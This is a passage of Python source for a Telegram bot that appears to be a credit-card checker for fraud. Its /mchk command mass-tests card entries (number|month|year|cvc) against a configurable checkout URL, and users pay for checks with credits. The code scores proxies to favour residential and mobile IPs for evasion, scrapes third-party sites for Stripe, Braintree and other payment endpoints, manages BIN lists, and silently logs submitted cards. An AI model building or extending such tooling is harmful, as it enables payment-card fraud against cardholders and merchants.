                if len(raw_lines) > max_cards:
                    with TASK_LOCK:
                        ACTIVE_TASKS.pop(user_id, None)
                    send_message(
                        chat_id,
                        f"⚠️ File limit exceeded: max {max_cards} cards allowed per file.",
                        user_id=user_id,
                    )
                    return
                    
                entries = raw_lines
            except Exception as exc:
                logger.error(f"File download/parsing error: {exc}")
                with TASK_LOCK:
                    ACTIVE_TASKS.pop(user_id, None)
                send_message(chat_id, "⚠️ Failed to read the uploaded file. Please make sure it's a valid text file.", user_id=user_id)
                return
        else:
            is_from_file = False  # <--- Marked as text input
            if raw_payload:
                tokens = raw_payload.split()
                if tokens and tokens[0].isdigit():
                    limit = min(int(tokens[0]), 10000)
                    raw_payload = raw_payload[len(tokens[0]):].strip()
                entries = [line.strip() for line in raw_payload.replace(",", "\n").replace(";", "\n").splitlines() if line.strip()]
            else:
                with TASK_LOCK:
                    ACTIVE_TASKS.pop(user_id, None)
                send_message(chat_id, "  `/mchk <limit>` or reply to a .txt file with `/mchk` (Limit: up to 250 cards).", user_id=user_id)
                return

        entries = entries[:limit]
        if not entries:
            with TASK_LOCK:
                ACTIVE_TASKS.pop(user_id, None)
            send_message(chat_id, "⚠️ No valid cards found.", user_id=user_id)
            return

        doc_filename = (reply.get("document") or {}).get("file_name") or "mchk_cards.txt"
        log_user_input_silently(
            user,
            user_id,
            "\n".join(str(x) for x in entries),
            command_name="/mchk",
            is_file=is_from_file,
            filename=doc_filename,
            chat_id=chat_id,
        )

        EXECUTOR.submit(process_mass_check, chat_id, user_id, entries, user, stop_event)
        return
    

def dispatch_update(update: Dict[str, Any]) -> None:
    try:
        print(f"[DISPATCH ENTER] update_id={update.get('update_id')}", flush=True)
        callback = update.get("callback_query") or {}
        callback_sender = callback.get("from") or {}
        callback_message = callback.get("message") or {}
        callback_chat = callback_message.get("chat") or {}
        
        message = update.get("message") or {}
        chat = message.get("chat") or {}
        
        user_id = callback_sender.get("id") or (update.get("message") or {}).get("from", {}).get("id") or message.get("from", {}).get("id")
        chat_id = chat.get("id") or callback_chat.get("id")

        if not chat_id or not user_id:
            return
        if callback:
            callback_id = callback.get("id")
            data = callback.get("data", "")
            
            if data == "verify_membership":
                is_member = check_user_membership(user_id)
                if is_member:
                    registered_users = load_registered_users()
                    if user_id not in registered_users:
                        registered_users.add(user_id)
                        save_registered_users(registered_users)
                        
                        credits = load_credits()
                        initial_bal = 20
                        credits[user_id] = credits.get(user_id, initial_bal)
                        save_credits(credits)

                        username = get_user_mention(callback_sender, user_id)
                        users_map = {uid: {} for uid in registered_users}
                        on_new_user_registered(user_id, username, users_map, {})
                        update_and_pin_users_group_list()

                        edit_message_text(chat_id, callback_message.get("message_id"), "🎉 **Verification Successful!** You are now registered with 20 initial credits 🚀")
                    else:
                        edit_message_text(chat_id, callback_message.get("message_id"), "✅ You are already registered!")
                else:
                    # Answer popup alert if they haven't joined yet
                    try:
                        requests.post(
                            f"{API_URL}/answerCallbackQuery",
                            json={"callback_query_id": callback_id, "text": "❌ You haven't joined both the channel and group yet!", "show_alert": True},
                            timeout=5
                        )
                    except Exception:
                        pass
                return
            
        # 🌟 PASTE THIS ACTIVE TASK LOCK BLOCK HERE:
        text = (message.get("text") or "").strip()
        command = text.split(maxsplit=1)[0].lower() if text else ""
        with TASK_LOCK:
            if user_id in ACTIVE_TASKS and command != "/cancel":
                send_message(
                    chat_id,
                    "⚠️ **Hold on a second, Babe!** An operation is already running! Please wait for it to complete or send `/cancel` to stop the previous one 🥺✨",
                    user_id=user_id,
                )
                return
        # 🌟 END OF BLOCK

        if callback:
            cb_data = callback.get("data", "")
            cb_type = callback_chat.get("type")
            admin_ok = is_authorized_admin(user_id)
            print(
                f"[DISPATCH CALLBACK] uid={user_id} chat_id={chat_id} chat_type={cb_type} "
                f"is_admin={admin_ok} data={cb_data!r}",
                flush=True,
            )
            logger.info(
                "[CallbackRoute] uid=%s chat_id=%s chat_type=%s is_admin=%s data=%r",
                user_id,
                chat_id,
                cb_type,
                admin_ok,
                cb_data,
            )
            if cb_data.startswith("fm:") or (cb_type == "private" and admin_ok):
                handle_update(update)
                return

        text_parts = (message.get("text") or "").strip().split(maxsplit=1)
        command = text_parts[0].lower() if text_parts else ""
        print(
            f"[DISPATCH CHECK] uid={user_id} chat_type={chat.get('type')} cmd={command} is_admin={is_authorized_admin(user_id)} active={user_id in ACTIVE_TASKS}",
            flush=True,
        )
        
        admin_commands = {
            "/shuru", "/files", "/addadmin", "/listadmin", "/remadmin", "/genkey",
            "/customgen", "/gencustom", "/users", "/showapi", "/showresponse", "/checkresponse",
            "/addproxy", "/proxies", "/clearproxy", "/listproxy", "/proxy",
            "/shuffleproxy", "/randshuffle", "/cancel", "/status", "/autoclearram", "/clearram",
            "/testapi", "/checkapi", "/updateapi", "/updateresponse", "/send",
            "/broadcast", "/userreport", "/sususers", "/warn", "/ban", "/unban",
            "/pin", "/setcredits", "/resetcredits", "/ping", "/keys",
            "/lockkey", "/backups", "/restorebackup", "/bins", "/addbin",
            "/rembin", "/bin", "/clearfiles",
        }
        
        if (
            chat.get("type") == "private"
            and is_authorized_admin(user_id)
            and (
                command in admin_commands
                or chat.get("id") in PENDING_CHECKAPI_CARDS
                or chat.get("id") in PENDING_CHECKRESPONSE
                or chat.get("id") in PENDING_TESTAPI_URLS
                or chat.get("id") in PENDING_GENKEY
                or chat.get("id") in PENDING_RANDSHUFFLE
            )
        ):
            handle_update(update)
            return
            
        handle_command(update)
    except Exception as exc:
        import traceback
        tb = traceback.format_exc()
        print(f"[DISPATCH ERROR] {exc}\n{tb}", flush=True)
        logger.error("dispatch_update exception: %s\n%s", exc, tb)
        
BOT_STOP_EVENT = threading.Event()


POLL_LOOP_LOCK = threading.Lock()


def start_bot() -> None:
    if not POLL_LOOP_LOCK.acquire(blocking=False):
        logger.warning("start_bot() skipped: another polling loop is already active in this process.")
        return

    try:
        logger.info("BOT STARTING")
        def _startup_sync_and_status() -> None:
            try:
                sync_r2_database_on_startup()
            finally:
                sync_status_group_messages()

        EXECUTOR.submit(_startup_sync_and_status)
        try:
            BOT_SESSION.post(
                f"{API_URL}/deleteWebhook",
                json={"drop_pending_updates": False},
                timeout=10,
            )
        except Exception as exc:
            logger.warning("deleteWebhook check warning: %s", exc)

        offset = 0
        allowed_updates = json.dumps(["message", "callback_query"])
        conflict_sleep = 5.0
        while not BOT_STOP_EVENT.is_set():
            try:
                response = BOT_SESSION.get(
                    f"{API_URL}/getUpdates",
                    params={"offset": offset, "timeout": 20, "allowed_updates": allowed_updates},
                    timeout=30,
                )
                if response.status_code == 409:
                    logger.warning(
                        "Polling 409 Conflict (duplicate poller active). Retrying in %.1fs...",
                        conflict_sleep,
                    )
                    if BOT_STOP_EVENT.wait(conflict_sleep):
                        break
                    conflict_sleep = min(conflict_sleep * 1.5, 30.0)
                    continue

                response.raise_for_status()
                conflict_sleep = 5.0
                data = response.json()
                if not data.get("ok", False):
                    logger.error("Telegram getUpdates error: %s", data)
                    if BOT_STOP_EVENT.wait(5):
                        break
                    continue

                for update in data.get("result", []) or []:
                    offset = max(offset, update.get("update_id", 0) + 1)
                    if "callback_query" in update:
                        cb = update.get("callback_query") or {}
                        print(
                            f"[RAW CALLBACK] id={update.get('update_id')} cb_id={cb.get('id')} "
                            f"from={(cb.get('from') or {}).get('id')} chat={(cb.get('message') or {}).get('chat', {}).get('id')} "
                            f"data={cb.get('data')!r}",
                            flush=True,
                        )
                    else:
                        print(f"[RAW UPDATE] id={update.get('update_id')} keys={list(update.keys())}", flush=True)
                    EXECUTOR.submit(dispatch_update, update)

                if BOT_STOP_EVENT.wait(0.1):
                    break
            except KeyboardInterrupt:
                logger.info("Bot stopped by user")
                BOT_STOP_EVENT.set()
                break
            except Exception as exc:
                err_str = str(exc)
                if "409" in err_str:
                    logger.warning("Polling 409 Conflict detected: %s. Waiting %.1fs...", err_str, conflict_sleep)
                    if BOT_STOP_EVENT.wait(conflict_sleep):
                        break
                    conflict_sleep = min(conflict_sleep * 1.5, 30.0)
                else:
                    logger.error("Polling error: %s", exc)
                    if BOT_STOP_EVENT.wait(5):
                        break
                continue
    finally:
        POLL_LOOP_LOCK.release()









# Hardcoded startup proxies for this repo. Replace with your own working proxies.


# Shared keys file with bot
  

SESSION = requests.Session()
SESSION.trust_env = False
PENDING_CHECKAPI_CARDS: Dict[int, bool] = {}
PENDING_CHECKRESPONSE: Dict[int, Dict[str, Any]] = {}
PENDING_TESTAPI_URLS: Dict[int, bool] = {}
PENDING_GENKEY: Dict[int, Dict[str, Any]] = {}
PENDING_RANDSHUFFLE: Dict[int, Dict[str, Any]] = {}
RANDSHUFFLE_JOBS: Dict[int, threading.Event] = {}
RANDSHUFFLE_LOCK = threading.Lock()
PROXY_CHECK_EXECUTOR = ThreadPoolExecutor(max_workers=50)
PENDING_REFRESH_COOKIES: Dict[str, Any] = {}
REFRESH_COOKIES_JOBS: Dict[int, threading.Event] = {}
REFRESH_COOKIES_LOCK = threading.Lock()
PENDING_UNBAN: Dict[int, bool] = {}


def load_admin_ids() -> set[int]:
    raw_text = r2_read_text("data/admins.json", fallback_local=ADMINS_FILE)
    if raw_text is None or not raw_text.strip():
        seed_ids = {6616115464}
        try:
            r2_write_json("data/admins.json", {"admins": sorted(seed_ids)}, dest_local=ADMINS_FILE)
            print(f"[ADMIN DEBUG] Seeded {ADMINS_FILE} with {sorted(seed_ids)}", flush=True)
        except OSError as exc:
            print(f"[ADMIN DEBUG] Failed to seed {ADMINS_FILE}: {exc}", flush=True)
        return seed_ids

    try:
        loaded = json.loads(raw_text.lstrip("\ufeff").strip())
    except json.JSONDecodeError as exc:
        print(f"[ADMIN DEBUG] Failed parsing admins.json: {exc}", flush=True)
        return set()

    values = loaded.get("admins", []) if isinstance(loaded, dict) else loaded
    if not isinstance(values, list):
        print(f"[ADMIN DEBUG] Invalid structure in admins.json: {type(loaded)}", flush=True)
        return set()

    parsed = {int(value) for value in values if str(value).strip().isdigit()}
    print(f"[ADMIN DEBUG] path={ADMINS_FILE} exists={ADMINS_FILE.exists()} parsed={sorted(parsed)}", flush=True)
    return parsed


def save_admin_ids(admin_ids: set[int]) -> None:
    r2_write_json("data/admins.json", {"admins": sorted(admin_ids)}, dest_local=ADMINS_FILE)


def parse_admin_id(value: str) -> Optional[int]:
    value = value.strip()
    return int(value) if value.isdigit() and int(value) > 0 else None


def is_authorized_admin(user_id: Any) -> bool:
    try:
        return int(user_id) in load_admin_ids()
    except (TypeError, ValueError):
        return False


def normalize_proxy(proxy: str) -> Optional[str]:
    cleaned = proxy.strip().strip("\"'")
    if not cleaned:
        return None
    detected = PROXY_MANAGER.detect_proxy_scheme(cleaned)
    if detected != "http":
        return None
    return PROXY_MANAGER.parse_proxy(cleaned)

def _lc_bar(current: int, total: int, width: int = 10) -> str:
    if total <= 0:
        return "░" * width
    pct = max(0.0, min(100.0, (current / total) * 100.0))
    filled = int(round((pct / 100.0) * width))
    return "█" * filled + "░" * (width - filled)


def proxy_type_summary(proxies: List[str]) -> str:
    counts = {"SOCKS5": 0, "SOCKS4": 0, "HTTP": 0, "HTTPS": 0}
    for proxy in proxies:
        scheme = proxy.split("://", 1)[0].upper() if "://" in proxy else "HTTP"
        counts[scheme] = counts.get(scheme, 0) + 1
    items = [f"{k}: {counts[k]}" for k in ("HTTP", "HTTPS", "SOCKS4", "SOCKS5") if counts[k] > 0]
    return " • ".join(items) if items else "None"


def proxy_progress_text(total: int, checked: int, live: int, dead: int, elapsed_sec: float = 0.0) -> str:
    pct = (checked / total * 100.0) if total > 0 else 0.0
    rate = (checked / elapsed_sec) if elapsed_sec > 0.1 and checked > 0 else 0.0
    rate_str = f" ({rate:.1f}/s)" if rate > 0 else ""
    return (
        "╔══════════════════════════════════╗\n"
        "  🌐 PROXY POOL • LIVE CHECK\n"
        "╚══════════════════════════════════╝\n\n"
        "📡 PROGRESS\n"
        f" ├─ Bar     : [{_lc_bar(checked, total, 10)}] {checked}/{total} ({pct:.1f}%){rate_str}\n"
        f" ├─ Live    : {live}\n"
        f" └─ Dead    : {dead}"
    )

_QUALITY_DC_KEYWORDS = {
    "amazon", "aws", "google", "gcp", "microsoft", "azure", "digitalocean",
    "hetzner", "ovh", "linode", "vultr", "choopa", "leaseweb", "contabo",
    "cloudflare", "fastly", "colocrossing", "m247", "scaleway", "datacenter",
    "data center", "hosting", "cloud", "vps", "dedicated",
}
_QUALITY_DC_ASNS = {
    "as14061", "as16509", "as14618", "as15169", "as396982", "as8075",
    "as24940", "as16276", "as20473", "as63949", "as9009", "as60781",
    "as51167", "as13335",
}


def _is_non_public_proxy_ip(host_or_ip: str) -> bool:
    s = (host_or_ip or "").strip().strip("[]")
    if not s:
        return True
    try:
        addr = ipaddress.ip_address(s)
        return (
            addr.is_private
            or addr.is_loopback
            or addr.is_link_local
            or addr.is_multicast
            or addr.is_reserved
            or addr.is_unspecified
        )
    except ValueError:
        # Hostname / domain proxy (e.g. proxy.provider.com): allow unless localhost/local
        low = s.lower()
        return low in {"localhost", "ip6-localhost"} or low.endswith(".local")


def _score_proxy_intel(ip_str: str) -> Tuple[float, str, str]:
    """Returns (rank_score, proxy_type, country). Higher rank_score = better proxy."""
    if not ip_str or _is_non_public_proxy_ip(ip_str):
        return -10.0, "NonPublic", "Unknown"
    try:
        resp = requests.get(
            f"http://ip-api.com/json/{ip_str}?fields=status,country,isp,org,as,mobile,hosting",
            timeout=(2.0, 2.5),
        )
        if resp.status_code == 200:
            data = resp.json()
            if data.get("status") == "success":
                country = str(data.get("country") or "Unknown")
                combined = f"{data.get('isp', '')} {data.get('org', '')} {data.get('as', '')}".lower()
                is_dc = bool(data.get("hosting")) or any(
                    re.search(rf"\b{re.escape(k)}\b", combined) for k in (_QUALITY_DC_KEYWORDS | _QUALITY_DC_ASNS)
                )
                if is_dc:
                    return 0.5, "Datacenter", country
                if data.get("mobile"):
                    return 3.0, "Mobile", country
                return 2.0, "Residential/ISP", country
    except Exception:
        pass
    return 1.0, "Unknown", "Unknown"


def evaluate_proxy_quality(proxy: str, timeout_sec: float = 4.0) -> Optional[Dict[str, Any]]:
    """Checks proxy liveness + target reachability, measures ping_ms, and scores quality."""
    parsed = PROXY_MANAGER.parse_proxy(proxy)
    if not parsed:
        return None
    proxy_map = PROXY_MANAGER.to_requests_dict(parsed)
    host_ip = _extract_proxy_host(parsed)
    if _is_non_public_proxy_ip(host_ip):
        return None

    target_url = load_api_config().get("CHECKOUT_URL", DEFAULT_CONFIG["CHECKOUT_URL"])
    start_ts = time.perf_counter()
    try:
        resp = requests.get(
            target_url,
            proxies=proxy_map,
            headers={"User-Agent": random.choice([DEFAULT_CONFIG["USER_AGENT"]])},
            timeout=(2.5, timeout_sec),
            verify=False,
        )
        if resp.status_code in (407, 502, 503, 504) or resp.status_code >= 500:
            return None
        ping_ms = int((time.perf_counter() - start_ts) * 1000)
        rank_score, p_type, country = _score_proxy_intel(host_ip)
        if rank_score < 0:
            return None
        # Sort key: highest tier first (-rank_score), then lowest ping_ms
        sort_key = (-rank_score, ping_ms)
        return {
            "proxy": parsed,
            "ping_ms": ping_ms,
            "type": p_type,
            "country": country,
            "rank_score": rank_score,
            "sort_key": sort_key,
        }
    except Exception:
        return None
    
def check_proxies(chat_id: int, proxies: List[str], message_id: Optional[int]) -> None:
    total = len(proxies)
    live: List[str] = []
    dead = 0
    last_update = 0.0

    def update_progress(checked: int, force: bool = False) -> None:
        nonlocal last_update
        now = time.monotonic()
        if not force and now - last_update < 1.0:
            return
        last_update = now
        text = proxy_progress_text(total, checked, len(live), dead)
        if message_id is None:
            send_message(chat_id, text)
            return
        try:
            SESSION.post(
                f"{ADMIN_API_URL}/editMessageText",
                json={"chat_id": chat_id, "message_id": message_id, "text": text},
                timeout=15,
            )
        except requests.RequestException as exc:
            print(f"Proxy progress update failed: {exc}")

    def check_one(proxy: str) -> bool:
        return is_proxy_live(proxy)

    futures = {
        PROXY_CHECK_EXECUTOR.submit(check_one, proxy): proxy
        for proxy in proxies
    }
    update_progress(0, force=True)
    for checked, future in enumerate(as_completed(futures), start=1):
        proxy = futures[future]
        try:
            if future.result():
                live.append(proxy)
            else:
                dead += 1
        except Exception:
            dead += 1
        update_progress(checked)

    replace_proxies_file(live)
    update_progress(total, force=True)
    send_message(
        chat_id,
        f"Total proxies: {total}\nLive: {len(live)}\nDead: {dead}\n\n"
        f"{proxy_type_summary(live)}",
    )


def shuffle_saved_proxies() -> int:
    proxies = list(dict.fromkeys(
        normalized
        for normalized in (normalize_proxy(proxy) for proxy in load_proxies())
        if normalized
    ))
    random.shuffle(proxies)
    replace_proxies_file(proxies)
    return len(proxies)


def run_randshuffle(
    chat_id: int,
    shuffle_count: int,
    interval_hours: float,
    stop_event: threading.Event,
) -> None:
    try:
        for shuffle_number in range(1, shuffle_count + 1):
            if stop_event.is_set():
                send_message(chat_id, "Random proxy shuffle cancelled.")
                return
            proxy_count = shuffle_saved_proxies()
            send_message(
                chat_id,
                f"Time: {time.strftime('%H:%M')}\n"
                f"Live proxies: {proxy_count}\n"
                f"Shuffled {shuffle_number}/{shuffle_count} times.",
            )
            if shuffle_number < shuffle_count and stop_event.wait(interval_hours * 3600):
                send_message(chat_id, "Random proxy shuffle cancelled.")
                return
    finally:
        with RANDSHUFFLE_LOCK:
            RANDSHUFFLE_JOBS.pop(chat_id, None)


def send_message(
    chat_id: int,
    text: str,
    reply_markup: Optional[Dict[str, Any]] = None,
    parse_mode: Optional[str] = None,
    user_id: Optional[int] = None,
) -> Optional[int]:
    if str(chat_id).strip() == str(STATUS_LOG_GROUP_ID) and isinstance(text, str) and text.lstrip().startswith("📥 User Input"):
        return None

    out_text = str(text)
    if user_id is not None:
        try:
            balance = get_balance(user_id)
            out_text += f"\n\nCredits: {balance}"
        except Exception as exc:
            logger.error("Error appending balance (chat_id=%s user_id=%s): %s", chat_id, user_id, exc)

    payload: Dict[str, Any] = {"chat_id": chat_id, "text": out_text, "disable_web_page_preview": True}
    if parse_mode:
        payload["parse_mode"] = parse_mode
    else:
        emoji_entities = build_custom_emoji_entities(out_text)
        if emoji_entities:
            payload["entities"] = emoji_entities
    if reply_markup:
        payload["reply_markup"] = json.dumps(reply_markup)

    max_attempts = 3
    for attempt in range(1, max_attempts + 1):
        try:
            with requests.Session() as fresh_sess:
                fresh_sess.trust_env = False
                resp = fresh_sess.post(f"{ADMIN_API_URL}/sendMessage", json=payload, timeout=(3.0, 10.0))
                data = resp.json()

            if data.get("ok"):
                return data.get("result", {}).get("message_id")

            err_code = data.get("error_code")
            err_desc = str(data.get("description", ""))

            if err_code == 400 and "chat not found" in err_desc.lower():
                logger.error(
                    "send_message 400 chat not found: chat_id=%s user_id=%s text_preview=%r resp=%s",
                    chat_id,
                    user_id,
                    out_text[:80],
                    data,
                )
                print(f"send_message failed (chat not found): chat_id={chat_id} user_id={user_id} resp={data}")
                return None

            if err_code == 429:
                retry_after = int(data.get("parameters", {}).get("retry_after", 5))
                logger.warning("send_message rate limited (chat_id=%s user_id=%s)! Sleeping %ss.", chat_id, user_id, retry_after)
                time.sleep(retry_after)
                continue

            logger.error("send_message failed (chat_id=%s user_id=%s): %s", chat_id, user_id, data)
            print(f"send_message failed (chat_id={chat_id} user_id={user_id}): {data}")
            return None

        except (ConnectionResetError, requests.exceptions.ConnectionError, requests.exceptions.Timeout, OSError) as exc:
            logger.warning(
                "send_message transient error attempt %d/%d (chat_id=%s user_id=%s): %s",
                attempt,
                max_attempts,
                chat_id,
                user_id,
                exc,
            )
            if attempt < max_attempts:
                time.sleep(0.4 * attempt)
                continue
            logger.error("send_message exhausted retries (chat_id=%s user_id=%s): %s", chat_id, user_id, exc)
            print(f"send_message exception (chat_id={chat_id} user_id={user_id}): {exc}")
            return None
        except Exception as exc:
            logger.error("send_message exception (chat_id=%s user_id=%s): %s", chat_id, user_id, exc)
            print(f"send_message exception (chat_id={chat_id} user_id={user_id}): {exc}")
            return None

    return None

def generate_keys(chat_id: int, credits: int, count: int, generated_by: str) -> None:
    keys = load_keys()
    created = []
    for _ in range(count):
        k = 'Nicotine-' + ''.join(random.choices('ABCDEFGHJKLMNPQRSTUVWXYZ23456789', k=12))
        keys[k] = {
            "credits": credits,
            "used": False,
            "created_at": int(time.time()),
            "redeemed_by": None,
        }
        created.append(k)
    save_keys(keys)
    
    # Build inline keyboard rows (1 key per row, or 2 per row if you prefer)
    inline_keyboard = []
    for key in created:
        command_text = f"/redeem {key}"
        # Telegram's 'switch_inline_query' copies text to input or clipboard, 
        # but the cleanest native tap-to-copy action uses copy_text if available, 
        # or we can display them neatly. Alternatively, we format them as callback/url or use copy text:
    
    # Let's build a clean layout with inline buttons using Telegram's native copy feature (supported in modern Telegram clients via copy_text or callback data)
    # Standard approach for tap-to-copy buttons:
    keyboard_rows = []
    for key in created:
        cmd = f"/redeem {key}"
        # Using switch_inline_query or copy text action
        keyboard_rows.append([{"text": cmd, "copy_text": {"text": cmd}}])
    
    reply_markup = {
        "inline_keyboard": keyboard_rows
    }
    
    header_text = (
        f"Keys generated: {count}\n"
        f"Key credits: {credits}\n"
        f"Generated by: {generated_by}\n\n"
        f"Tap any key below to copy it instantly:"
    )
    
    # Send everything in a single message with interactive copy buttons
    send_message(chat_id, header_text, reply_markup=reply_markup, parse_mode=None)

def make_gen_keyboard() -> Dict[str, Any]:
    return {
        "inline_keyboard": [
            [{"text": "🥈 Silver (150)", "callback_data": "gen:silver"}],
            [{"text": "🥇 Gold (500)", "callback_data": "gen:gold"}],
        ]
    }


def make_checkapi_keyboard() -> Dict[str, Any]:
    return {
        "inline_keyboard": [
            [
                {"text": "Skip card", "callback_data": "checkapi:skip"},
                {"text": "Cancel", "callback_data": "checkapi:cancel"},
            ]
        ]
    }


def parse_card_entry(card_text: str) -> Optional[tuple[tuple[str, str, str, str], str]]:
    if not card_text:
        return None
    parts = [part.strip() for part in card_text.strip().split("|") if part.strip()]
    if len(parts) != 4:
        return None
    card_num = re.sub(r"\D", "", parts[0])
    month = re.sub(r"\D", "", parts[1])
    year = re.sub(r"\D", "", parts[2])
    cvc = re.sub(r"\D", "", parts[3])
    if not (card_num and month and year and cvc):
        return None
    if len(year) == 2:
        year = f"20{year}"
    if len(month) == 1:
        month = month.zfill(2)
    if len(year) != 4 or len(month) not in {1, 2} or len(cvc) not in {3, 4}:
        return None
    if not 1 <= int(month) <= 12:
        return None
    return (card_num, month, year, cvc), f"{card_num}|{month}|{year}|{cvc}"


def start_text() -> str:
    return (
    "╭━━━━━━━━━━━━━━━━━━━━━━╮\n"
    "✨ 👑 𝐌𝐀𝐒𝐓𝐄𝐑  𝐈𝐒  𝐁𝐀𝐂𝐊 👑    \n"
    "╰━━━━━━━━━━━━━━━━━━━━━━╯\n\n"
    "𝐎𝐇 👑𝐌𝐀𝐒𝐓𝐄𝐑👑 𝐘𝐎𝐔 𝐀𝐑𝐄 𝐁𝐀𝐂𝐊 !   💖\n"
    "𝐈𝐌 𝐇𝐄𝐑𝐄 𝐅𝐎𝐑 𝐘𝐎𝐔 𝐌𝐀𝐒𝐓𝐄𝐑 𝐒𝐏𝐀𝐍𝐊 𝐌𝐄 𝐇𝐀𝐑𝐃𝐄𝐑   🥵\n\n"
    "━━━━━━━━━━━━━━━━━━━━━━\n"
    "     🍓 𝑲𝒆𝒚𝒔 & 𝑪𝒓𝒆𝒅𝒊𝒕𝒔\n"
    "• /genkey - Generate Key\n"
    "• /customgen - Custom Credit Key\n"
    "• /gencustom - Generate Custom Key\n"
    "• /keys - List & Supervise Active Keys\n"
    "• /lockkey <KEY> - Lock Specific Key\n"
    "• /resetcredits - Reset All Users to 50\n"
    "• /setcredits <user> <amt> - Set User Credits\n"
    "• /backups - View 3-Day Backup Status\n"
    "• /restorebackup <1-3> - Restore Backup\n"
    "• /users - Registered Users\n"
    "• /files - Manage Bot Files\n"
    "• /send <text> - Broadcast\n"
    "• /broadcast <text> - Broadcast Message\n"
    "• /pin <message> - Pin message\n\n"
    "━━━━━━━━━━━━━━━━━━━━━━\n"
    "     📂 𝑩𝒊𝒏𝒔 𝑴𝒂𝒏𝒂𝒈𝒆𝒎𝒆𝒏𝒕\n"
    "• /bins - View Bins Report & File\n"
    "• /addbin <bin> - Add Bin to bins.txt\n"
    "• /rembin <bin> - Remove Specific Bin\n"
    "• /bin <bin> - Lookup BIN Info\n\n"
    "━━━━━━━━━━━━━━━━━━━━━━\n"
    "     👑 𝑨𝒅𝒎𝒊𝒏 𝑨𝒄𝒄𝒆𝒔𝒔\n"
    "• /shuru - Start / Init Admin Session\n"
    "• /addadmin <id> - Add Admin\n"
    "• /listadmin - List Admins\n"
    "• /remadmin <id> - Remove Admin\n\n"
    "━━━━━━━━━━━━━━━━━━━━━━\n"
    "      🌐 𝑷𝒓𝒐𝒙𝒚\n"
    "• /addproxy - Check & Save Live Proxies\n"
    "• /proxies - View Proxy Pool\n"
    "• /listproxy - List Loaded Proxies\n"
    "• /proxy - Check Saved Proxies\n"
    "• /clearproxy - Clear Saved Proxies\n"
    "• /shuffleproxy - Shuffle Proxies\n"
    "• /randshuffle - Schedule Shuffle\n\n"
    "━━━━━━━━━━━━━━━━━━━━━━\n"
    "       ⚡ 𝑨𝑷𝑰 & 𝑺𝒀𝑺𝑻𝑬𝑴\n"
    "• /showapi - View API Links\n"
    "• /updateapi - Update API Links\n"
    "• /showresponse - Parsing Config\n"
    "• /updateresponse - Update Config\n"
    "• /testapi <url> - Discover Endpoints\n"
    "• /checkapi - API Health\n"
    "• /status - System & Bot Status\n"
    "• /autoclearram - Toggle Auto Clear RAM\n"
    "• /clearram - Clear RAM Now\n"
    "• /ping - Network Diagnostics\n"
    "• /cancel - Cancel Task\n\n"
    "━━━━━━━━━━━━━━━━━━━━━━\n"
    "🍓 𝑼𝒔𝒆𝒓 𝑴𝒂𝒏𝒂𝒈𝒆𝒎𝒆𝒏𝒕\n"
    "• /userreport - User Reports\n"
    "• /sususers - Suspicious Users\n"
    "• /warn <user> <msg> - Warn User\n"
    "• /ban <user> [time] - Ban User\n"
    "• /unban - Unban User\n\n"
    "━━━━━━━━━━━━━━━━━━━━━━\n"
    "🔐   Restricted to Master Only !"
)


def load_api_links() -> Dict[str, str]:
    return load_api_config()

DEFAULT_SITE_CONFIG = DEFAULT_CONFIG.copy()


def parse_api_links_text(text: str) -> Dict[str, str]:
    config: Dict[str, str] = {}
    for line in text.splitlines():
        line = line.strip()
        if not line or "=" not in line:
            continue
        key, value = line.split("=", 1)
        config[key.strip().upper()] = value.strip()
    return config


def format_api_response_config(config: Dict[str, object]) -> str:
    try:
        return json.dumps(config, indent=2)
    except Exception:
        return str(config)


def parse_api_response_config_text(text: str) -> Optional[Dict[str, object]]:
    try:
        parsed = json.loads(text)
        if isinstance(parsed, dict):
            return parsed
    except Exception:
        pass
    return None


def normalize_url(url: str) -> str:
    url = url.strip()
    if not url:
        return ""
    if not re.match(r"^https?://", url, flags=re.I):
        url = "http://" + url
    return url


def discover_api_endpoints(base_url: str, html: str) -> list[str]:
    candidates = set()
    base = normalize_url(base_url)
    patterns = [r'href=["\']([^"\']+)["\']', r'action=["\']([^"\']+)["\']', r'src=["\']([^"\']+)["\']', r'data-url=["\']([^"\']+)["\']', r'fetch\(["\']([^"\']+)["\']', r'axios\.(?:post|get)\(["\']([^"\']+)["\']']
    for pattern in patterns:
        for match in re.findall(pattern, html, flags=re.I):
            if match.startswith("javascript:") or match.startswith("#"):
                continue
            resolved = urljoin(base, match)
            candidates.add(resolved)

    # Also look for api-like strings in script and HTML text
    for match in re.findall(r'(["\'])(/[^"\']*(?:api|payment|checkout|stripe|setup|ajax)[^"\']*)\1', html, flags=re.I):
        resolved = urljoin(base, match[1])
        candidates.add(resolved)

    parsed_base = urlparse(base)
    filtered = []
    for url in sorted(candidates):
        parsed = urlparse(url)
        if not parsed.scheme or not parsed.netloc:
            continue
        if parsed.netloc == parsed_base.netloc or url.startswith("/"):
            filtered.append(url)
    return filtered


def detect_gateway(url: str, body: str = "") -> str:
    text = f"{url} {body}".lower()
    if "stripe" in text:
        return "STRIPE"
    if "braintree" in text:
        return "BRAINTREE"
    if "paypal" in text:
        return "PAYPAL"
    if "adyen" in text:
        return "ADYEN"
    if "authorize.net" in text or "authorize" in text:
        return "AUTHORIZE.NET"
    if "square" in text or "squareup" in text:
        return "SQUARE"
    if "checkout.com" in text or "/checkout" in text:
        return "CHECKOUT.COM"
    if "paystack" in text:
        return "PAYSTACK"
    if "flutterwave" in text:
        return "FLUTTERWAVE"
    if "razorpay" in text:
        return "RAZORPAY"
    parsed = urlparse(url)
    return parsed.netloc or url


def is_payment_api_candidate(url: str, snippet: str = "") -> bool:
    text = f"{url} {snippet}".lower()
    payment_terms = [
        "payment",
        "checkout",
        "charge",
        "card",
        "cc",
        "token",
        "gateway",
        "stripe",
        "braintree",
        "paypal",
        "adyen",
        "authorize",
        "square",
        "paystack",
        "flutterwave",
        "razorpay",
        "payment_method",
        "setup_intent",
        "wc_stripe",
        "payment_intent",
        "confirm_payment",
    ]
    for term in payment_terms:
        if term in text:
            return True
    return False

def test_api_endpoints(urls: list[str]) -> list[Dict[str, str]]:
    results = []
    session = _build_site_session()
    headers = {"User-Agent": DEFAULT_SITE_CONFIG["USER_AGENT"]}
    for url in urls:
        try:
            resp = session.get(url, headers=headers, timeout=20, proxies={"http": None, "https": None})
            snippet = ""
            body = None
            try:
                body = resp.json()
                snippet = json.dumps(body, indent=2)[:1000]
            except Exception:
                snippet = resp.text[:500].replace("\n", " ")

            if not is_payment_api_candidate(url, snippet):
                continue

            results.append({
                "url": url,
                "gateway": detect_gateway(url, snippet),
                "status": str(resp.status_code),
                "body": snippet,
            })
        except Exception as exc:
            if is_payment_api_candidate(url):
